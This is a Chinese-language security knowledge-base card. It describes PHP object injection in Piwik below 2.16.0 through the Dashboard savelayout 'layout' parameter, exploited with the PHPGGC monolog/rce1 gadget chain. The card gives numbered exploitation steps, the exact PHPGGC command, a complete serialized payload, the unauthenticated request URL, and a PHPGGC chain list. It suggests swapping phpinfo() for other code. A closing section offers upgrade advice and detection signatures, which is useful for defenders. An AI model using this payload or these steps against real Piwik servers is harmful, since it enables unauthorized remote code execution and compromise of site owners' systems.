---
id: web-php-deserialization-piwik-savelayout-layout-object-injection-phpggc-monolog-rce
title: Piwik < 2.16.0 Dashboard savelayout 的 layout 参数对象注入：依赖 Monolog 时用 PHPGGC monolog/rce1 链（SyslogUdpHandler→BufferHandler assert）执行任意 PHP 代码
type: scenario
domain: web
path: web/php/deserialization
technique: piwik-savelayout-layout-object-injection-phpggc-monolog-rce
tags:
- php
- piwik
- deserialization
- object-injection
- unserialize
- monolog
- phpggc
- pop-chain
- gadget-chain
- rce
cve: []
affected_versions: < 2.16.0（原文：Piwik 版本低于 2.16.0）
severity: critical
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1513
  verified_at: '2026-12-22T07:39:16+08:00'
  notes: 已对照原文全文与本地图 01/02 核对：Piwik 低于 2.16.0 的 Dashboard savelayout layout 参数对象注入、PHPGGC monolog/rce1（SyslogUdpHandler 包 BufferHandler，processors 含 assert）序列化 payload 经 phpinfo 回显实证、截图请求含 __test| 前缀，均与原文与截图一致；原文未给出 Piwik 侧 unserialize 源码与 __test| 前缀机制已如实标注，confidence=medium 合理；affected_versions 取自原文「版本低于 2.16.0」，表述合规；工具介绍部分未单独建卡，dedup 无同链重复。
url: /docs/web/php/deserialization/web-php-deserialization-piwik-savelayout-layout-object-injection-phpggc-monolog-rce/
draft: false
kb_aliases:
- Piwik savelayout 对象注入
- Piwik 2.16.0 对象注入
- Piwik layout unserialize
- Piwik Dashboard PHP Object Injection
- phpggc Monolog/RCE1 打 Piwik
- savelayout layout 反序列化
---

## 一句话结论

Piwik 2.16.0 之前的版本存在对象注入（应用对用户可控数据调用 `unserialize()`）：目标依赖 Monolog 等通用库时，可用开源 gadget 链工具 PHPGGC 生成 `monolog/rce1` 序列化 payload（`Monolog\Handler\SyslogUdpHandler` 包 `BufferHandler`，`processors=['current','assert']`），写入 `Dashboard` 的 `savelayout` 动作 `layout` 参数，反序列化后把 `buffer` 中的 PHP 代码交给 `assert` 执行，实现远程代码执行（原文以 `phpinfo()` 验证）。

## 原理

- **对象注入**：原文称 Piwik 2.16.0 之前存在允许调用 `unserialize()` 的漏洞，攻击者可控数据进入 `unserialize()`。PHP 对象注入能否升级为 RCE，取决于应用 classpath 里能否找到由魔术方法串联的 POP 链；不知道源码时只能靠猜链，效率很低。
- **为什么本例容易构链**：Piwik 使用了 Symfony、Zend、Monolog 等通用库（原文）。开源工具 PHPGGC（PHPGGC 类比 Java 的 ysoserial，命令行可列出链并生成序列化 payload）已为主流 PHP 框架/库（Laravel、Symfony、SwiftMailer、Monolog、SlimPHP、Doctrine、Guzzle 等）预置了 RCE/file_write 链，按目标依赖选链即可。
- **Monolog/RCE1 链**：原文 `./phpggc monolog/rce1 'phpinfo();' -s` 生成的 payload 以 `Monolog\Handler\SyslogUdpHandler` 的 `%00*%00socket` 属性放入一个 `Monolog\Handler\BufferHandler` 对象；该 BufferHandler 的 `%00*%00buffer` 为 `[['phpinfo();', 'level'=>null]]`、`%00*%00processors` 为 `['current','assert']`。反序列化后经魔术方法/析构处理链触发 BufferHandler 的刷新逻辑，把 buffer 记录交给 `assert` 处理函数 → 执行其中的 PHP 代码（PHP 5.x 下 assert 对字符串求值）。`phpggc -l` 列出 Monolog/RCE1 适用 Monolog 1.18 <= 1.23、Monolog/RCE2 适用 1.5 <= 1.17，向量为 `__destruct`。
- **入口参数**：原文截图里的请求为 `GET /index.php?module=Dashboard&action=savelayout&token_auth=anonymous&layout=__test|<序列化 payload>`（未 URL 编码时需自行编码）。原文文字只说“将攻击载荷写入到正确的位置”，未解释 `layout` 值开头 `__test|` 前缀的来历与该动作 `unserialize` 的具体代码，复现需对照 Piwik 源码确认。
- **输出形态**：`-s` 选项下 payload 中 protected 属性名显示为 `%00*%00<属性名>`（如 `%00*%00socket`），便于直接放进 URL query 参数。

## 触发条件

- Piwik 版本低于 2.16.0（原文明确）。
- 能访问 `Dashboard` 模块 `savelayout` 动作并控制 `layout` 参数（原文截图请求带 `token_auth=anonymous`）。
- 依赖中存在适用该链的 Monolog 版本（monolog/rce1 1.18–1.23；低版本可试 RCE2 1.5–1.17），classpath 中可自动加载 Monolog 类。
- 目标 PHP 版本允许 `assert` 对字符串求值（原文验证环境为 PHP 5.5.9）。

## 利用步骤

1. 确认目标为 Piwik 且版本 < 2.16.0，确认依赖里有 Monolog。
2. 本机用 PHPGGC 生成 payload：`./phpggc monolog/rce1 'phpinfo();' -s`。
3. 把生成的序列化串放入 `Dashboard` 的 `savelayout` 请求的 `layout` 参数（原文截图形态为 `...&layout=__test|<payload>`），按需 URL 编码后发送。
4. 响应页面出现 phpinfo 输出（原文截图），说明代码执行成立；把 `phpinfo();` 换成其他 PHP 代码即可进一步利用。

## PoC

生成命令与输出（原文截图 01，逐字）：

```text
$ ./phpggc monolog/rce1 'phpinfo();' -s
O:32:"Monolog\Handler\SyslogUdpHandler":1:{s:9:"%00*%00socket";O:29:"Monolog\Handler\BufferHandler":7:{s:10:"%00*%00handler";r:2;s:13:"%00*%00bufferSize";i:-1;s:9:"%00*%00buffer";a:1:{i:0;a:2:{i:0;s:10:"phpinfo();";s:5:"level";N;}}s:8:"%00*%00level";N;s:14:"%00*%00initialized";b:1;s:14:"%00*%00bufferLimit";i:-1;s:13:"%00*%00processors";a:2:{i:0;s:7:"current";i:1;s:6:"assert";}}}
```

原文截图 02 中的请求形态（浏览器地址栏）：

```text
/index.php?module=Dashboard&action=savelayout&token_auth=anonymous&layout=__test|O:32:"Monolog\Handler\SyslogUdpHandler":1:{...}
```

响应为 PHP 5.5.9 的 phpinfo 页面。

PHPGGC 链列表节选（原文 `./phpggc -l` 输出）：

```text
Guzzle/FW1       6.0.0 <= 6.3.0    file_write   __destruct
Laravel/RCE1     5.4.27            rce          __destruct
Monolog/RCE1     1.18 <= 1.23      rce          __destruct
Monolog/RCE2     1.5 <= 1.17       rce          __destruct
Slim/RCE1        3.8.1             rce          __toString
SwiftMailer/FW1  5.1.0 <= 5.4.8    file_write   __toString
```

## 变体与关联

- 选链思路：未知源码时先看目标框架/依赖（composer 特性、报错、静态资源等），再从 PHPGGC 选对应库的链（如 Laravel/RCE1、Slim/RCE1、SwiftMailer/FW1、Guzzle/FW1 等），命令形态为 `./phpggc <chain> <参数>`。
- 关联：[[web-php-deserialization-http-cache-phar-file-get-contents-monolog-rce]]（同样基于 PHPGGC Monolog/RCE1 的 `SyslogUdpHandler`/`BufferHandler` 链，入口为 phar 反序列化）。
- 关联：[[web-php-deserialization-laravel11-monolog-termwind-file-write]]、[[web-php-rce-flarum-custom-css-phar-monolog-rce]]、[[web-php-deserialization-webpagetest-rkey-phar-is-dir-monolog-rce]]（其他 Monolog/phar 链场景）。
- 关联：[[web-php-rce-piwik-superuser-plugin-upload-install-hook-webshell]]（另一条 Piwik 后台插件上传 RCE，需要 superuser 权限，与本卡未授权对象注入入口不同）。
- 边界：原文未给出 Piwik 侧触发 `unserialize()` 的源码与 `__test|` 前缀机制；若目标 Monolog 版本不在链适用范围需换链；PHP 8 起 assert 不再对字符串求值、PHP 7 起亦有限制，遇高版本 PHP 需改链内 sink。

## 检测与防御

- 升级 Piwik 到 2.16.0 及以上。
- 业务中避免对用户输入使用 `unserialize()`（原文提到许多 CMS/框架已禁用并改用 `json_decode()`）；必须使用时加 HMAC 签名或白名单，不接收客户端直接序列化串。
- 检测：请求参数（尤其 `layout` 等 base 参数）中出现 `O:\d+:"`、`%00*%00`、`Monolog\Handler`、`SyslogUdpHandler`、`BufferHandler`、`assert` 等序列化对象特征；出现 `token_auth=anonymous` 且带长序列化串的 `savelayout` 请求。
- 加固：及时升级 PHP 与依赖库，减少可选 gadget 类；对关键参数做格式/长度白名单。
